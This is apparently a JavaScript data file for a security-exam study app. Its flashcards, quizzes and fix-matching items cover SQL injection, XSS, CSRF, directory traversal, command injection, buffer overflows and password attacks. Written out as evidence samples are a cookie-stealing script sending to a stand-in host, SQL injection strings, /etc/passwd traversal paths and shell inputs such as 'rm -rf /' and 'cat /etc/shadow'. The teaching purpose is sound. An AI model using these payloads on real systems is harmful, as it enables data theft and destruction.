// study/data/application-attacks.js
// Application and password attacks: injection (SQL, command), XSS, CSRF, buffer overflow, race
// conditions, privilege escalation, directory traversal, plus password attacks and crypto attacks.
// Learn mode is 'cards'. Practice: an attack-from-evidence sort, a fix match, a quiz and flashcards.
(function () {
  'use strict';

  const EVIDENCE = [
    { id: 'e1', text: "Login field contains:  ' OR 1=1 --", answer: 'SQL injection' },
    { id: 'e2', text: "Search box: '; DROP TABLE users; --", answer: 'SQL injection' },
    { id: 'e3', text: 'Comment field contains: <script>fetch("//evil.example/?c="+document.cookie)</script>', answer: 'XSS' },
    { id: 'e4', text: 'A forum post makes every viewer\'s browser run the attacker\'s script', answer: 'XSS' },
    { id: 'e5', text: 'GET /download?file=../../../../etc/passwd', answer: 'Directory traversal' },
    { id: 'e6', text: 'GET /images?name=..%2f..%2fwindows%2fwin.ini', answer: 'Directory traversal' },
    { id: 'e7', text: 'Input of 5,000 "A" characters crashes the service and changes its return address', answer: 'Buffer overflow' },
    { id: 'e8', text: 'Hidden image on another site: <img src="https://bank.example/transfer?to=eve&amt=900">', answer: 'CSRF' },
    { id: 'e9', text: 'A logged-in user visits a page that silently submits a form to their bank', answer: 'CSRF' },
    { id: 'e10', text: 'One password, "Spring2026!", tried against every account once', answer: 'Password spraying' },
    { id: 'e11', text: 'Low-and-slow logins with the same common password across 3,000 users', answer: 'Password spraying' },
    { id: 'e12', text: 'Ping field input: 8.8.8.8; cat /etc/shadow', answer: 'Command injection' },
  ];

  const FIXES = [
    { id: 'f1', term: 'SQL injection', answer: 'Parameterised queries (prepared statements)' },
    { id: 'f2', term: 'XSS', answer: 'Output encoding and a content security policy' },
    { id: 'f3', term: 'CSRF', answer: 'Anti-CSRF tokens and SameSite cookies' },
    { id: 'f4', term: 'Buffer overflow', answer: 'Bounds checking, memory-safe languages, ASLR/DEP' },
    { id: 'f5', term: 'Directory traversal', answer: 'Canonicalise paths and allow-list files' },
    { id: 'f6', term: 'Password spraying', answer: 'MFA and banning common passwords' },
    { id: 'f7', term: 'Credential stuffing', answer: 'MFA and breached-password checks' },
    { id: 'f8', term: 'Race condition (TOCTOU)', answer: 'Atomic operations and locking' },
    { id: 'f9', term: 'Rainbow tables', answer: 'Salted password hashes' },
  ];

  StudyData.add({
    id: 'application-attacks',
    name: 'Application & Password Attacks',

    terms: [
      { term: 'Injection', def: 'Untrusted input is run as code or commands: SQL, OS command, LDAP, XML injection.' },
      { term: 'SQL injection', def: 'Input changes a database query, to read, change or delete data.' },
      { term: 'Cross-site scripting (XSS)', def: 'A site sends an attacker\'s script to other users\' browsers. Stored, reflected or DOM-based.' },
      { term: 'CSRF', def: 'Cross-site request forgery: a site makes a logged-in user\'s browser send an unwanted request to another site.' },
      { term: 'Buffer overflow', def: 'Writing more data than a memory buffer holds, overwriting nearby memory, sometimes to run code.' },
      { term: 'Race condition', def: 'A flaw where timing between operations matters. TOCTOU: time of check to time of use.' },
      { term: 'Privilege escalation', def: 'Gaining higher rights than granted: vertical (user to admin) or horizontal (to another user).' },
      { term: 'Directory traversal', def: 'Using ../ in paths to reach files outside the intended folder.' },
      { term: 'Memory injection', def: 'Inserting code into a running process\'s memory, as in DLL injection.' },
      { term: 'Brute force', def: 'Trying every possible password. Online against a login, or offline against stolen hashes.' },
      { term: 'Password spraying', def: 'A few common passwords tried against many accounts, avoiding lockouts.' },
      { term: 'Credential stuffing', def: 'Trying username/password pairs leaked from other sites.' },
      { term: 'Downgrade attack', def: 'Forcing a connection to use an older, weaker protocol or cipher.' },
      { term: 'Collision attack', def: 'Finding two inputs with the same hash to forge signatures. The birthday attack makes this easier.' },
    ],

    learn: {
      view: 'cards',
      intro: 'Attacks on software and on passwords. Pick a card, or press Play.',
      groups: [
        { id: 'inj', label: 'Injection' },
        { id: 'web', label: 'Web' },
        { id: 'mem', label: 'Memory and logic' },
        { id: 'pw', label: 'Passwords and crypto' },
      ],
      cards: [
        { id: 'sqli', group: 'inj', title: 'SQL injection', summary: 'Input that rewrites the database query.', code: { cmd: "SELECT * FROM users WHERE name = '' OR 1=1 --' AND pass = '...'", out: "-- 1=1 is always true and -- comments out the password check" }, text: 'Fix with **parameterised queries**, which keep data and code separate, plus input validation and least-privilege database accounts.' },
        { id: 'cmd', group: 'inj', title: 'Command injection', summary: 'Input that runs OS commands.', text: 'A "ping this host" box that passes `8.8.8.8; rm -rf /` to a shell. Avoid shells; allow-list input.' },
        { id: 'xss', group: 'web', title: 'Cross-site scripting', summary: 'The attacker\'s script runs in your browser on a trusted site.', facts: { Stored: 'Saved on the site (a comment)', Reflected: 'Bounced from a crafted link', 'DOM-based': 'Created by the page\'s own scripts' }, text: 'Steals cookies and sessions. **Output encoding**, input validation and a content security policy prevent it.' },
        { id: 'csrf', group: 'web', title: 'CSRF', summary: 'Your browser, logged in, sends a request you didn\'t mean.', text: 'Because the browser attaches the cookie automatically. **Anti-CSRF tokens** and **SameSite** cookies stop it.' },
        { id: 'trav', group: 'web', title: 'Directory traversal', summary: '../../ to escape the web folder.', text: 'Reads files like /etc/passwd. Normalise the path, then check it is inside the allowed folder.' },
        { id: 'bof', group: 'mem', title: 'Buffer overflow', summary: 'Too much input overwrites memory.', text: 'Can crash the program or overwrite the return address to run injected code. Protections: bounds checks, memory-safe languages, **ASLR** and **DEP**.' },
        { id: 'race', group: 'mem', title: 'Race conditions', summary: 'Two things happen in the wrong order.', text: '**TOCTOU**: a file is checked, then swapped before use. Double-spending a gift card with two simultaneous requests is another.' },
        { id: 'priv', group: 'mem', title: 'Privilege escalation', summary: 'From a foothold to full control.', facts: { Vertical: 'User → admin or root', Horizontal: 'User A → user B' }, text: 'Often via unpatched local flaws, misconfigured services or SUID files. See [Linux permissions](#linux-permissions).' },
        { id: 'other', group: 'mem', title: 'Other application flaws', summary: 'Malicious updates, memory injection, and more.', facts: { 'Malicious update': 'A trusted update channel delivers malware', 'Memory injection': 'Code put into another process (DLL injection)', 'Resource reuse': 'Leftover data in reused memory or storage' } },
        { id: 'brute', group: 'pw', title: 'Brute force & dictionary', summary: 'Guessing, systematically.', text: '**Online**: against a live login; stopped by lockouts and MFA. **Offline**: against stolen hashes at billions per second; stopped by salted, slow hashes.' },
        { id: 'spray', group: 'pw', title: 'Spraying & stuffing', summary: 'Many accounts, few guesses each.', text: '**Spraying** tries "Winter2026!" on every account. **Stuffing** replays leaked username/password pairs. MFA defeats both.' },
        { id: 'crypto', group: 'pw', title: 'Cryptographic attacks', summary: 'Downgrades, collisions, birthday attacks.', text: 'A **downgrade** forces weak SSL/TLS; a **collision** forges a hash match; the **birthday** paradox means collisions are found far sooner than you\'d guess.' },
      ],
    },

    practice: {
      tabs: [
        { id: 'evidence', label: 'Read the evidence', type: 'sort', intro: 'Which attack does each log entry or input show? 10 rounds.' },
        { id: 'fixes', label: 'Attack → Fix', type: 'match' },
        { id: 'quiz', label: 'Quiz', type: 'quiz' },
        { id: 'cards', label: 'Flashcards', type: 'deck' },
      ],
      items: EVIDENCE,
      deck: 'terms',
      sort: {
        rounds: 10, mix: 'even',
        options: ['SQL injection', 'XSS', 'Directory traversal', 'Buffer overflow', 'CSRF', 'Password spraying', 'Command injection'],
        question: 'Which attack is this?', noun: 'pieces of evidence',
        name: (r) => r.text, answer: (r) => r.answer,
        explain: (r) => ({ 'SQL injection': 'Quotes and SQL keywords in input.', XSS: 'A script tag aimed at other users\' browsers.', 'Directory traversal': '../ sequences in a file path.', 'Buffer overflow': 'Oversized input corrupting memory.', CSRF: 'A forged request riding the user\'s session.', 'Password spraying': 'One password, many accounts.', 'Command injection': 'A shell separator (;) followed by a command.' })[r.answer],
      },
      match: { roundSize: [6, 8], modes: [{ id: 'fixes', label: 'Attack → Fix', items: FIXES, term: (r) => r.term, answer: (r) => r.answer, say: (p) => `${p.row.term}: ${p.row.answer}` }] },
      quiz: [
        { q: "A log shows the username  admin' --  . What attack is this?", choices: ['SQL injection', 'XSS', 'CSRF', 'Directory traversal'], answer: 0, explain: 'The quote closes the string and -- comments out the rest.' },
        { q: 'What is the best defence against SQL injection?', choices: ['Parameterised queries', 'A WAF alone', 'Longer passwords', 'Encryption at rest'], answer: 0, explain: 'The query structure can\'t be changed by input.' },
        { q: 'A malicious script stored in a product review runs in every visitor\'s browser. What type?', choices: ['Stored XSS', 'Reflected XSS', 'CSRF', 'SQL injection'], answer: 0, explain: 'It\'s saved on the server.' },
        { q: 'Which attack makes a logged-in user\'s browser submit a request they didn\'t intend?', choices: ['CSRF', 'XSS', 'SQL injection', 'Session fixation'], answer: 0, explain: 'The browser automatically includes the session cookie.' },
        { q: 'A URL contains ../../../etc/passwd. What attack is this?', choices: ['Directory traversal', 'Command injection', 'XSS', 'LDAP injection'], answer: 0, explain: 'It climbs out of the web root.' },
        { q: 'Which protections make buffer overflow exploits harder?', choices: ['ASLR and DEP', 'SPF and DKIM', 'WPA3 and 802.1X', 'RAID and UPS'], answer: 0, explain: 'Randomised memory and non-executable data areas.' },
        { q: 'An attacker tries "Password1" against all 2,000 company accounts. What is this?', choices: ['Password spraying', 'Brute force', 'Credential stuffing', 'Rainbow table attack'], answer: 0, explain: 'One password, many accounts, avoiding lockouts.' },
        { q: 'Leaked credentials from a gaming site are tried on a bank\'s login. What is this?', choices: ['Credential stuffing', 'Password spraying', 'Dictionary attack', 'Pass the hash'], answer: 0, explain: 'It relies on password reuse.' },
        { q: 'Which defeats precomputed rainbow tables?', choices: ['Salting', 'Longer usernames', 'Encryption in transit', 'Account lockout'], answer: 0, explain: 'Each salt needs its own table.' },
        { q: 'A program checks a file\'s permissions, then the file is swapped before it is opened. What is this?', choices: ['TOCTOU race condition', 'Buffer overflow', 'Integer overflow', 'Memory leak'], answer: 0, explain: 'Time of check to time of use.' },
        { q: 'A normal user exploits a bug to gain root. What is this?', choices: ['Vertical privilege escalation', 'Horizontal privilege escalation', 'Lateral movement', 'Pivoting'], answer: 0, explain: 'Moving up to higher privilege.' },
        { q: 'An attacker forces a client and server to agree on an old, weak TLS version. What is it?', choices: ['Downgrade attack', 'Collision attack', 'Replay attack', 'Birthday attack'], answer: 0, explain: 'Disable old versions on servers.' },
        { q: 'Which attack is made easier by the birthday paradox?', choices: ['Hash collisions', 'SQL injection', 'Phishing', 'ARP poisoning'], answer: 0, explain: 'Collisions turn up far sooner than intuition suggests.' },
        { q: 'A web form passes input straight to the shell. Input "8.8.8.8 && whoami" returns "www-data". What is this?', choices: ['Command injection', 'SQL injection', 'XSS', 'CSRF'], answer: 0, explain: 'OS commands are being run from input.' },
        { q: 'Which control stops most online password attacks, even with a guessed password?', choices: ['MFA', 'Password expiry', 'Complexity rules', 'Security questions'], answer: 0, explain: 'The attacker lacks the second factor.' },
        { q: 'A trusted vendor\'s software update channel delivers malware to customers. What is this?', choices: ['Malicious update', 'Buffer overflow', 'Watering hole', 'Typosquatting'], answer: 0, explain: 'A supply-chain attack through updates.' },
        { q: 'Which web defence blocks scripts from untrusted sources from running at all?', choices: ['Content Security Policy', 'HSTS', 'CORS', 'Cookies'], answer: 0, explain: 'CSP tells the browser which script sources are allowed.' },
      ],
    },
  });
})();
